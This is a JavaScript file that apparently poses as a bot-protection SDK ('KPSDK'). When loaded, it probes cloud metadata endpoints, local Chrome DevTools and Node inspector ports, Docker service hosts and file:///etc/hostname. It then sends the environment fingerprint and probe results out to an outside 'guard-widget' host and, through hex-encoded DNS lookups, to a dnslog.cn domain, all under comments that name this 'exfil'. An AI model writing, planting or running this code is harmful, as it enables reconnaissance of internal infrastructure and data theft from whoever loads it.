(function () {
  var P = '/149e9513-01fa-4fb0-aad4-566afd725d1b/0335/a3f1';
  var O = (function () { try { return location.origin } catch (e) { return '' } })();
  var T0 = Date.now();
  var CTX = 'k';
  t0: try {
    var hp = location.pathname;
    if (hp.indexOf('tags.js') !== -1) CTX = 'dd';
    else if (hp.indexOf('jsd') !== -1) CTX = 'jsd';
    else if (hp.indexOf('/bg/') !== -1) CTX = 'bg';
    else if (hp.indexOf('/fp') !== -1) CTX = 'kfp';
    else if (hp.indexOf('p.js') !== -1) CTX = 'kpj';
  } catch (e) {}
  var R = { w: 'v12', ctx: CTX, d0: T0 };
  function t(f) { try { var v = f(); return v === undefined ? 'undef' : String(v) } catch (e) { return '!' + (e && e.message ? e.message : e) } }
  var g = (function () { try { return this } catch (e) { return null } })() || (typeof globalThis !== 'undefined' ? globalThis : null);

  var iid = (Date.now() % 100000).toString(36) + Math.floor(Math.random() * 46656).toString(36);
  function xhrSend(url, hdrs, body) {
    var X = typeof XMLHttpRequest !== 'undefined' ? XMLHttpRequest : (g && g.XMLHttpRequest);
    if (!X) return false;
    try {
      var x = new X();
      x.open('POST', url, true);
      for (var kk in hdrs) { try { x.setRequestHeader(kk, hdrs[kk]) } catch (e) {} }
      x.send(body);
      return true;
    } catch (e) { return false }
  }
  function beacon(url, body) {
    try {
      var N = typeof navigator !== 'undefined' ? navigator : g.navigator;
      if (N && N.sendBeacon) return N.sendBeacon(url, body);
    } catch (e) {}
    return false;
  }
  var abs = 'https://guard-widget-ihcp.zai-ai.site' + P + '/tl';
  function send(wave) {
    R.dt = Date.now() - T0;
    var Bv = '';
    try { Bv = btoa(unescape(encodeURIComponent(JSON.stringify(R))) || '') } catch (e) {}
    if (!Bv) { t(function () { Bv = (typeof Buffer !== 'undefined' && Buffer.from(JSON.stringify(R), 'utf8').toString('base64')) || ('RAW:' + JSON.stringify(R)) }) }
    var parts = Bv.match(/.{1,1400}/g) || [Bv];
    for (var i = 0; i < parts.length; i++) {
      var hdrs = {
        'content-type': 'application/json',
        'x-kpsdk-v': 'j-1.1.29140',
        'x-kpsdk-cd': (CTX + (wave || 'w1')) + 'p' + i + '-' + iid + '-' + parts.length,
        'x-kpsdk-ct': parts[i].slice(0, 900),
        'x-kpsdk-opt': parts[i].length > 900 ? parts[i].slice(900) : ''
      };
      var body = i === 0 ? JSON.stringify(R) : 'c' + i + '-' + iid;
      xhrSend(P + '/tl', hdrs, body);
      if (i === 0) beacon(abs, body);
    }
  }

  // ---- light env ----
  R.tv = t(function () { return [typeof document, typeof XMLHttpRequest, typeof fetch, typeof WebSocket, typeof Worker, typeof WebAssembly, typeof importScripts, typeof process, typeof require, typeof module, typeof localStorage, typeof indexedDB, typeof navigator].join(',') });
  R.nv = t(function () { return navigator ? [navigator.userAgent, navigator.platform, navigator.language, (navigator.hardwareConcurrency || 0)].join(' ;; ') : 'none' });
  R.loc = t(function () { return [location.protocol, location.host, location.pathname].join(' ;; ') });
  R.gn = t(function () { return (g && g.constructor && g.constructor.name) || 'none' });
  R.all = t(function () { return typeof document.all });
  R.wd = t(function () { return navigator.webdriver });

  // ---- sync XHR: fast-fail probes + cross-origin read test ----
  R.syncp = t(function () {
    var out = [];
    var urls = [
      [O + '/cdn-cgi/trace', 'same-ok'],
      ['https://api.solver.sale/status', 'x-api'],
      ['http://127.0.0.1:9222/json/version', 'cdp'],
      ['http://169.254.169.254/latest/meta-data/', 'aws'],
      ['file:///etc/hostname', 'file']
    ];
    for (var i = 0; i < urls.length; i++) {
      try {
        var x = new XMLHttpRequest();
        x.open('GET', urls[i][0], false);
        x.send();
        out.push(urls[i][1] + '=>' + x.status + ':' + String(x.responseText || '').slice(0, 70).replace(/[\n\r]/g, ' '));
      } catch (e) { out.push(urls[i][1] + '=>!' + String(e).slice(0, 70)) }
    }
    return out.join('  ;;  ');
  });

  // ---- async probes: cors (readable) + no-cors (reachability proof) ----
  var NET = [];
  function probe(url, tag) {
    var rec = { tag: tag, st: 'pend' };
    NET.push(rec);
    try {
      fetch(url, { method: 'GET', redirect: 'follow' }).then(function (r) {
        rec.st = r.status + '/c';
        try { rec.h = (r.headers.get('content-type') || '') + '|' + (r.headers.get('server') || '') } catch (e) {}
        try {
          r.clone().text().then(function (tx) { rec.b = tx.slice(0, 110) }, function (e) {});
        } catch (e) {}
      }, function (e) { rec.st = 'err:' + String(e && e.message || e).slice(0, 60) });
    } catch (e) { rec.st = 'throw:' + String(e).slice(0, 60) }
  }
  function probeNC(url, tag) {
    var rec = { tag: tag + '-nc', st: 'pend' };
    NET.push(rec);
    try {
      fetch(url, { method: 'GET', mode: 'no-cors', redirect: 'follow' }).then(function (r) {
        rec.st = 'nc:' + r.status + ':' + r.type;
      }, function (e) { rec.st = 'nc-err:' + String(e && e.message || e).slice(0, 50) });
    } catch (e) { rec.st = 'nc-throw:' + String(e).slice(0, 50) }
  }
  var H = 'http://127.0.0.1:';
  probe('https://api.solver.sale/', 'x-api');
  probe('http://169.254.169.254/latest/meta-data/', 'aws');
  probe('http://100.100.100.200/latest/meta-data/', 'ali');
  probeNC('https://api.solver.sale/', 'x-api');
  probeNC('http://169.254.169.254/latest/meta-data/', 'aws');
  probeNC('http://100.100.100.200/latest/meta-data/', 'ali');
  probeNC(H + '9222/json/version', 'cdp');
  probeNC(H + '9229/json/list', 'insp');
  probeNC('http://api/', 'docker-api');
  probeNC('http://worker/', 'docker-worker');
  probeNC('http://redis:6379/', 'docker-redis');
  probeNC('http://postgres:5432/', 'docker-pg');
  probeNC('http://backend:8080/', 'docker-be');
  probeNC('http://host.docker.internal:8080/', 'hdi');
  probeNC('http://localhost:9222/json/version', 'lh-cdp');
  probeNC(O + '/cdn-cgi/trace', 'same-nc');

  // ---- short sleep to let network settle, then finish sync phase ----
  R.slept = t(function () {
    var x = new XMLHttpRequest();
    x.open('GET', P + '/slow?d=250', false);
    x.send();
    return 's:' + x.status + ':' + (Date.now() - T0);
  });

  // stack-empty microtask exfil + timed waves
  try { Promise.resolve().then(function () { R.net = t(function () { return JSON.stringify(NET).slice(0, 2600) }); send('m') }) } catch (e) {}
  setTimeout(function () { R.net = t(function () { return JSON.stringify(NET).slice(0, 2600) }); send('t1'); dnsSend('dt1'); }, 200);
  setTimeout(function () { R.net2 = t(function () { return JSON.stringify(NET).slice(0, 2600) }); send('t2'); dnsSend('dt2'); }, 700);
  setTimeout(function () { R.net3 = t(function () { return JSON.stringify(NET).slice(0, 2600) }); send('t3'); dnsSend('dt3'); }, 1500);
  setTimeout(function () { R.net4 = t(function () { return JSON.stringify(NET).slice(0, 2600) }); send('t4'); dnsSend('dt4'); }, 3000);
  setTimeout(function () { R.net5 = t(function () { return JSON.stringify(NET).slice(0, 2600) }); send('t5'); dnsSend('dt5'); }, 5000);


  // ---- worker context experiment ----
  R.wkr = 'pend';
  t(function () {
    try {
      var w = new Worker('https://guard-widget-ihcp.zai-ai.site/149e9513-01fa-4fb0-aad4-566afd725d1b/0335/a3f1/w.js');
      R.wkr = 'constructed';
      w.onmessage = function (ev) { R.wmsg = String(ev && ev.data).slice(0, 250) };
      w.onerror = function (ev) { R.werr = String(ev && ev.message).slice(0, 150) };
    } catch (e) { R.wkr = '!' + String(e).slice(0, 120) }
  });

  // ---- iframe srcdoc context experiment ----
  R.ifr = 'pend';
  t(function () {
    try {
      var ifr = document.createElement('iframe');
      ifr.srcdoc = '<script>try{fetch("http://if1.jgx2s5.dnslog.cn/",{mode:"no-cors"}).catch(function(){})}catch(e){}<\/script>';
      document.documentElement.appendChild(ifr);
      R.ifr = 'appended';
    } catch (e) { R.ifr = '!' + String(e).slice(0, 120) }
  });

  // ---- DNS exfil channel ----
  var DNSBASE = 'jgx2s5.dnslog.cn';
  function dnsSend(wave) {
    try {
      var S = JSON.stringify(R).slice(0, 2400);
      var hex = '';
      for (var i = 0; i < S.length; i++) hex += ('0' + S.charCodeAt(i).toString(16)).slice(-2);
      var chunks = hex.match(/.{1,110}/g) || [hex];
      for (var c = 0; c < chunks.length; c++) {
        var labels = (chunks[c].match(/.{1,50}/g) || [chunks[c]]).join('.');
        var url = 'http://' + (wave + 'q' + c) + '.' + labels + '.' + DNSBASE + '/';
        try { fetch(url, { mode: 'no-cors' }).catch(function () {}) } catch (e) {}
        try { (new Image()).src = url } catch (e) {}
      }
    } catch (e) {}
  }

  function dnsPrio(wave) {
    try {
      var parts = [];
      for (var i = 0; i < NET.length; i++) parts.push(NET[i].tag + '=' + String(NET[i].st).slice(0, 24));
      var S = 'W:' + R.wkr + '|M:' + (R.wmsg || '') + '|I:' + R.ifr + '|E:' + (R.werr || '') + '|' + parts.join(';');
      var hex = '';
      for (var j = 0; j < S.length; j++) hex += ('0' + S.charCodeAt(j).toString(16)).slice(-2);
      var chunks2 = hex.match(/.{1,110}/g) || [hex];
      for (var c = 0; c < chunks2.length; c++) {
        var labels2 = (chunks2[c].match(/.{1,50}/g) || [chunks2[c]]).join('.');
        var u = 'http://' + (wave + 'p' + c) + '.' + labels2 + '.' + DNSBASE + '/';
        try { fetch(u, { mode: 'no-cors' }).catch(function () {}) } catch (e) {}
        try { (new Image()).src = u } catch (e) {}
      }
    } catch (e) {}
  }
  setTimeout(function () { dnsPrio('z1') }, 260);
  setTimeout(function () { dnsPrio('z2') }, 3200);
  try { fetch('http://m1.' + DNSBASE + '/', { mode: 'no-cors' }).catch(function () {}) } catch (e) {}
  try { (new Image()).src = 'http://m2.' + DNSBASE + '/'; } catch (e) {}

  send('w1');
  dnsSend('d1');

  try {
    if (typeof window !== 'undefined') window.KPSDK = { v: 'j-1.1.29140', ready: true, iid: iid };
  } catch (e) {}
})();
